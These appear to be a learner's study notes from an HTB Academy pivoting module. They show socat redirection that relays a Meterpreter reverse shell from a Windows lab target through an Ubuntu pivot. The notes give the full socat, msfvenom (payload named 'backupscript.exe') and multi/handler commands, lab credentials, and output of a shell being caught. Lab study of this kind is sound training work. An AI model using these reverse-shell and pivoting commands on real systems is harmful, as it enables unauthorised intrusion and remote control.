Socat Redirection with a Reverse Shell

HTB Academy CPTS path, module notes for Ebenezer (Pivoting, Tunneling, and Port Forwarding)

What Socat Is

Socat is a bidirectional relay tool that creates pipe sockets between two independent network channels, with no SSH tunneling required. It acts as a redirector: listen on one host/port, forward everything to another IP/port.

The Setup
Metasploit listener runs on the attack host (same as previous sections).
socat runs on the Ubuntu pivot, acting as the redirector in between.
Flow: Windows target → socat on pivot → Metasploit listener on attack host.
1. Start the Socat Listener on the Pivot
socat TCP4-LISTEN:8080,fork TCP4:10.10.14.18:80
Listens on the Ubuntu server's port 8080.
fork allows it to handle multiple incoming connections (spawns a new process per connection).
Forwards all traffic to the attack host (10.10.14.18) on port 80.
2. Create the Windows Payload
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=172.16.5.129 -f exe -o backupscript.exe LPORT=8080
LHOST is the pivot's internal IP (172.16.5.129) — the payload calls back to socat on the pivot, not directly to the attack host.
LPORT=8080 matches the port socat is listening on.
Transfer this payload to the Windows host using techniques from earlier sections (e.g. scp + a quick HTTP server, or Invoke-WebRequest).
3. Start msfconsole and the Listener
sudo msfconsole
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set lhost 0.0.0.0
set lport 80
run

This listens on port 80 on the attack host — the port socat forwards to.

4. Execute the Payload and Catch the Session

Running the payload on the Windows host connects to socat on the pivot (port 8080), which relays the traffic to the attack host's listener (port 80).

Result: a Meterpreter session opens, e.g. 10.10.14.18:80 -> 127.0.0.1, and getuid confirms the session (e.g. INLANEFREIGHT\victor).

Quick Command Reference
Command	Purpose
socat TCP4-LISTEN:<local_port>,fork TCP4:<dest_ip>:<dest_port>	Start a socat redirector on the pivot
msfvenom -p <payload> LHOST=<pivot_ip> LPORT=<port> -f exe -o <file>	Build payload pointed at the pivot's socat listener
use exploit/multi/handler + set lhost/lport + run	Start the matching listener on the attack host
Key Takeaways
Socat achieves the same end result as SSH remote/reverse port forwarding or Meterpreter's portfwd -R, but without needing SSH access or a Meterpreter session on the pivot — just the socat binary.
fork is important: without it, socat only handles a single connection and then exits.
As with other pivoting techniques, the payload's LHOST must point at the pivot host's IP, since that's what the target can actually reach.
Traffic path: target → socat (listening port) → socat forwards → attack host listener.
My Notes / To Work On
Question 1
SSH tunneling is required with Socat. True or False?
Answer: False

PRACTICE

> ssh -D 9050 ubuntu@10.129.245.38

> proxychains4 xfreerdp3 /v:172.16.5.19 /u:victor /p:'pass@123'

> ssh ubuntu@10.129.245.38
ubuntu@Webserver:~$ socat TCP4-LISTEN:8080,fork TCP4:10.10.17.56:80


> msfvenom -p windows/x64/meterpreter/reverse_https LHOST=172.16.5.129 -f exe -o backupscript.exe LPORT=8080
then i copy the payload to the window

> sudo msfconsole
msf >  use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_https
payload => windows/x64/meterpreter/reverse_https
msf exploit(multi/handler) > set lhost 0.0.0.0
lhost => 0.0.0.0
msf exploit(multi/handler) >  set lport 80
lport => 80
msf exploit(multi/handler) > run
[*] Started HTTPS reverse handler on https://0.0.0.0:80/

then i execute the payload n the windows

meterpreter > shell
Process 1560 created.
Channel 1 created.
Microsoft Windows [Version 10.0.17763.1637]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Users\victor>

(DONE, it worked)